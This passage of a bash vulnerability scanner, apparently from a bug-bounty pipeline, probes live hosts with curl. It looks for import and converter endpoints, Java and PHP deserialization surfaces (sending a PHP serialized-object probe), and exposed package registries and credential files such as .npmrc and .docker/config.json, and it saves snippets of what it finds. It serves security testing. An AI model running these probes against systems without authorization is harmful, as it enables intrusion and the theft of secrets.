            CODE=$(curl -sk -o /dev/null -w "%{http_code}" --max-time 5 \
                "${host}${ep_path}" 2>/dev/null || echo "0")
            # A (fix): flag only codes that show the endpoint EXISTS and is reachable/handling
            # input — 200/201 (accessible), 302 (login redirect), 400/405/422 (exists, rejects
            # GET/validates). Drop 301 (generic redirect) and 401/403 (blocked flood).
            case "$CODE" in
                200|201|302|400|405|422)
                    log_vuln "[IMPORT] Endpoint exists (HTTP $CODE): ${host}${ep_path}"
                    echo "[IMPORT-ENDPOINT] ${host}${ep_path} | HTTP $CODE" >> "$FINDINGS_DIR/import_export/endpoints.txt"
                    ;;
            esac
        done

        # ── File converter exposure (ExifTool, ImageMagick, FFmpeg vectors) ──
        for CONV_PATH in \
            "/convert" "/api/convert" "/process" "/render" \
            "/thumbnail" "/preview" "/api/preview" \
            "/pdf" "/api/pdf" "/export/pdf" "/generate/pdf" \
            "/diagram" "/api/diagram" "/kroki" "/plantuml"; do
            CODE=$(curl -sk -o /dev/null -w "%{http_code}" --max-time 5 \
                "${host}${CONV_PATH}" 2>/dev/null || echo "0")
            if [ "$CODE" = "200" ] || [ "$CODE" = "405" ]; then
                log_vuln "[IMPORT] File converter endpoint (${CODE}): ${host}${CONV_PATH} — test ExifTool/ImageMagick RCE"
                echo "[CONVERTER-ENDPOINT] ${host}${CONV_PATH} | HTTP $CODE" >> "$FINDINGS_DIR/import_export/converters.txt"
            fi
        done

    done <<< "$LIVE_HOSTS"

    # ── URL-based import (git flag injection surface) ──
    IMPORT_URL_ENDPOINTS=$(grep -iE "/(import|clone|mirror|fetch).*(url|uri|repo|source)" \
        "$ORDERED_SCAN" 2>/dev/null | head -10 || true)
    if [ -n "$IMPORT_URL_ENDPOINTS" ]; then
        while IFS= read -r url; do
            [ -z "$url" ] && continue
            log_vuln "[IMPORT] URL import endpoint detected — test git flag injection: $url"
            echo "[GIT-FLAG-INJECTION-CANDIDATE] $url" >> "$FINDINGS_DIR/import_export/git_injection.txt"
        done <<< "$IMPORT_URL_ENDPOINTS"
    fi

    IMPORT_COUNT=$(count_vuln "$FINDINGS_DIR/import_export/endpoints.txt")
    [ "$IMPORT_COUNT" -gt 0 ] && log_ok "[IMPORT] $IMPORT_COUNT import/export endpoint(s) found — high-priority manual test surface"
fi

# ── Check 9: Deserialization Probes ──────────────────────────────────────────
if ! skip_has deserialize; then
    log_info "Check 9: Deserialization Probes"
    mkdir -p "$FINDINGS_DIR/deserialize"

    # recon writes live/urls.txt, never live/httpx_live.txt — use the canonical
    # fallback chain so this check actually iterates hosts.
    LIVE_HOSTS=$(_resolve_live_hosts 20)
    [ -z "$LIVE_HOSTS" ] && log_warn "[DESERIALIZE] No live-hosts input found (live/urls.txt) — endpoint probing skipped"

    while IFS= read -r host; do
        [ -z "$host" ] && continue

        # ── Java deserialization: detect AC ED 00 05 magic bytes in responses ──
        # Also check for endpoints that accept serialized objects
        for JAVA_PATH in \
            "/api/deserialize" "/api/object" "/rpc" "/remoting" \
            "/invoker" "/jmxinvokerservlet" "/web-console/invoker" \
            "/cluster/pickled" "/api/pickle" "/api/marshal"; do
            RESP_HEADERS=$(curl -skI --max-time 5 "${host}${JAVA_PATH}" 2>/dev/null || true)
            CODE=$(echo "$RESP_HEADERS" | grep -oE "HTTP/[0-9.]+ [0-9]+" | tail -1 | awk '{print $2}')
            CT=$(echo "$RESP_HEADERS" | grep -i "content-type" | head -1)
            if echo "$CT" | grep -qi "java-serialized\|application/x-java\|x-java-serialized"; then
                log_vuln "[DESERIALIZE] Java serialized object endpoint: ${host}${JAVA_PATH} — ysoserial candidate"
                echo "[JAVA-DESER] ${host}${JAVA_PATH} | $CT" >> "$FINDINGS_DIR/deserialize/findings.txt"
            fi
            # JMX/JBoss/WebLogic common deser paths. Only fires for explicitly
            # Java-specific paths (invoker/jmx/remoting) — generic paths returning
            # 400/500 produce nothing, which is what was causing false positives.
            # A live-handler code (200/401/403) plus a corroborating signal
            # (java-serialized CT or an RMI/JMX body marker) is a confirmed finding;
            # everything else on a Java-specific path is a manual-followup candidate.
            if echo "$JAVA_PATH" | grep -qi "invoker\|jmx\|remoting"; then
                case "$CODE" in
                200|401|403)
                    BODY=$(curl -sk --max-time 5 "${host}${JAVA_PATH}" 2>/dev/null | head -c 4096 || true)
                    if echo "$CT" | grep -qi "java\|x-java-serialized\|application/octet-stream" \
                       || echo "$BODY" | grep -qi "jmx\|JBoss\|RMI\|InvokerServlet\|MBean"; then
                        log_vuln "[DESERIALIZE] Java RMI/JMX endpoint (HTTP $CODE): ${host}${JAVA_PATH}"
                        echo "[JAVA-RMI] ${host}${JAVA_PATH} | HTTP $CODE" >> "$FINDINGS_DIR/deserialize/findings.txt"
                    else
                        echo "[JAVA-RMI-CANDIDATE] ${host}${JAVA_PATH} | HTTP $CODE" >> "$FINDINGS_DIR/deserialize/findings.txt"
                    fi ;;
                400|500)
                    # A JBoss /invoker/JMXInvokerServlet typically returns 500 to a
                    # bare GET (the servlet tries to deserialize the empty body and
                    # throws) — the classic ysoserial target. Keep it as a candidate
                    # for manual follow-up rather than dropping the signal entirely.
                    echo "[JAVA-RMI-CANDIDATE] ${host}${JAVA_PATH} | HTTP $CODE" >> "$FINDINGS_DIR/deserialize/findings.txt" ;;
                esac
            fi
        done

        # ── PHP object injection: detect unserialize() call surfaces ──
        PHP_TARGETS=$(grep -iE "\.(php)(\?|$)" "$ORDERED_SCAN" 2>/dev/null | \
            grep -iE "data=|object=|session=|token=|payload=" | head -10 || true)
        if [ -n "$PHP_TARGETS" ]; then
            while IFS= read -r url; do
                [ -z "$url" ] && continue
                # Send PHP serialized string — O:4:"Test":0:{} — look for fatal error leaking class name
                RESP=$(curl -sk --max-time 5 \
                    -G --data-urlencode "data=O:4:\"Test\":0:{}" "$url" 2>/dev/null || true)
                if echo "$RESP" | grep -qi "unserialize\|__wakeup\|__destruct\|class.*not.*found\|Fatal error"; then
                    log_vuln "[DESERIALIZE] PHP object injection surface: $url"
                    echo "[PHP-DESER] $url" >> "$FINDINGS_DIR/deserialize/findings.txt"
                fi
            done <<< "$PHP_TARGETS"
        fi

    done <<< "$LIVE_HOSTS"

    DESER_COUNT=$(count_vuln "$FINDINGS_DIR/deserialize/findings.txt")
    [ "$DESER_COUNT" -gt 0 ] && log_ok "[DESERIALIZE] $DESER_COUNT deserialization surface(s) — requires manual ysoserial/PHPGGC follow-up"
fi

# ── Check 10: Supply Chain Exposure ──────────────────────────────────────────
if ! skip_has supplychain; then
    log_info "Check 10: Supply Chain Exposure"
    mkdir -p "$FINDINGS_DIR/supply_chain"

    # recon writes live/urls.txt, never live/httpx_live.txt — use the canonical
    # fallback chain so this check actually iterates hosts.
    LIVE_HOSTS=$(_resolve_live_hosts 30)
    [ -z "$LIVE_HOSTS" ] && log_warn "[SUPPLY-CHAIN] No live-hosts input found (live/urls.txt) — endpoint probing skipped"

    while IFS= read -r host; do
        [ -z "$host" ] && continue

        # ── Internal package registries ──
        for REG_PATH in \
            "/artifactory" "/artifactory/api/system/ping" \
            "/nexus" "/nexus/service/rest/v1/status" \
            "/repository" "/npm" "/pypi" "/maven" \
            "/.npmrc" "/packages" "/registry" \
            "/api/packages" "/api/v1/packages"; do
            CODE=$(curl -sk -o /dev/null -w "%{http_code}" --max-time 5 \
                "${host}${REG_PATH}" 2>/dev/null || echo "0")
            case "$CODE" in
                200|201|401)
                    RESP=$(curl -sk --max-time 5 "${host}${REG_PATH}" 2>/dev/null || true)
                    if echo "$RESP" | grep -qi "artifactory\|nexus\|jfrog\|npm\|pypi\|maven\|registry"; then
                        log_vuln "[SUPPLY-CHAIN] Package registry exposed (HTTP $CODE): ${host}${REG_PATH}"
                        echo "[REGISTRY-EXPOSED] ${host}${REG_PATH} | HTTP $CODE" >> "$FINDINGS_DIR/supply_chain/findings.txt"
                    fi ;;
            esac
        done

        # ── Exposed credential/config files ──
        for CRED_PATH in \
            "/.npmrc" "/.pypirc" "/.m2/settings.xml" \
            "/pip.conf" "/requirements.txt" \
            "/Gemfile.lock" "/package-lock.json" \
            "/composer.lock" "/yarn.lock" \
            "/docker-compose.yml" "/docker-compose.yaml" \
            "/.docker/config.json" "/Dockerfile"; do
            CODE=$(curl -sk -o /dev/null -w "%{http_code}" --max-time 5 \
                "${host}${CRED_PATH}" 2>/dev/null || echo "0")
            if [ "$CODE" = "200" ]; then
                RESP=$(curl -sk --max-time 5 "${host}${CRED_PATH}" 2>/dev/null || true)
                # Soft-404 / SPA guard: these cred/config files (Dockerfile, .npmrc, lockfiles,
                # docker-compose.yml, settings.xml) are ALL plaintext — never HTML. A SPA/CDN
                # catch-all that serves index.html with HTTP 200 for ANY path (e.g. /Dockerfile)
                # otherwise satisfied the loose keyword filter below ("auth"/"key"/"token" appear
                # in ordinary markup / CSRF metas) and shipped a fabricated HIGH "cred file
                # exposed" for a file that does not exist. Drop HTML bodies before keyword-match.
                if echo "$RESP" | head -c 512 | grep -qiE "<!doctype html|<html|<head|<body|<script"; then
                    continue
                fi
                if echo "$RESP" | grep -qiE "password|token|secret|auth|key|credential|registry_url|//npm|@scope"; then
                    log_vuln "[SUPPLY-CHAIN] Credential file exposed: ${host}${CRED_PATH}"
                    echo "[CRED-FILE] ${host}${CRED_PATH}" >> "$FINDINGS_DIR/supply_chain/findings.txt"
                    # Save snippet (first 5 lines, no full secrets in log)
                    echo "$RESP" | head -5 >> "$FINDINGS_DIR/supply_chain/snippets.txt" 2>/dev/null || true
                fi
            fi
        done

    done <<< "$LIVE_HOSTS"

    SC_COUNT=$(count_vuln "$FINDINGS_DIR/supply_chain/findings.txt")
    [ "$SC_COUNT" -gt 0 ] && log_ok "[SUPPLY-CHAIN] $SC_COUNT supply chain exposure(s) — review $FINDINGS_DIR/supply_chain/"
fi

# ── Summary ───────────────────────────────────────────────────────────────────
log_info "Scan Complete. Consolidating..."
{
    echo "Scan Date : $(date)"
    echo "Target    : $TARGET"
    # This tier is scanner.sh's time-based-blind probe ONLY (linear-scaling
    # confirmed). Error/boolean/UNION SQLi is confirmed separately by hunt.py's
    # sqlmap phase into findings/sqlmap/ and folded in by the reporter — so this
    # counter is NOT the total SQLi coverage. Labelled explicitly to avoid a
    # misleading "0" reading as "no SQLi" before the sqlmap phase has run.
    echo "Verified SQLi PoCs (scanner time-based) : $({ grep -c "SQLI-POC-VERIFIED" "$FINDINGS_DIR/sqli/timebased_candidates.txt" 2>/dev/null || echo 0; } | head -1)"
    echo "Verified RCE PoCs    : $(count_vuln "$FINDINGS_DIR/upload/verified_rce_pocs.txt")"
    echo "Verified Upload Only : $(count_vuln "$FINDINGS_DIR/upload/verified_upload_pocs.txt")"
    echo "XSS (dalfox)         : $(count_vuln "$FINDINGS_DIR/xss/dalfox_results.txt")"
    echo "XSS (XSStrike WAF)   : $(count_vuln "$FINDINGS_DIR/xss/xsstrike_results.txt")"
    echo "CSP Missing          : $(count_vuln "$FINDINGS_DIR/misconfig/csp_missing.txt")"
    echo "CSP Weak             : $(count_vuln "$FINDINGS_DIR/misconfig/csp_weak.txt")"
    echo "SSTI Confirmed       : $(count_vuln "$FINDINGS_DIR/ssti/ssti_candidates.txt")"
    echo "MFA Bypass Findings  : $(count_vuln "$FINDINGS_DIR/mfa/findings.txt")"
    echo "SAML/SSO Findings    : $(count_vuln "$FINDINGS_DIR/saml/findings.txt")"
    echo "Import/Export        : $(count_vuln "$FINDINGS_DIR/import_export/endpoints.txt")"
    echo "Deserialization      : $(count_vuln "$FINDINGS_DIR/deserialize/findings.txt")"
    echo "Supply Chain         : $(count_vuln "$FINDINGS_DIR/supply_chain/findings.txt")"
} > "$FINDINGS_DIR/summary.txt"
cat "$FINDINGS_DIR/summary.txt"

# P1 fail-closed exit: if any invoked tool crashed (hard signal / timeout), exit non-zero
# so hunt.py's run_live records the SCAN phase as degraded. A clean 0 would hide the loss.
if [ "${SCAN_CRASHES:-0}" -gt 0 ]; then
    log_warn "$SCAN_CRASHES tool crash(es) recorded during scan — exiting non-zero (coverage degraded)"
    exit 2
fi
exit 0
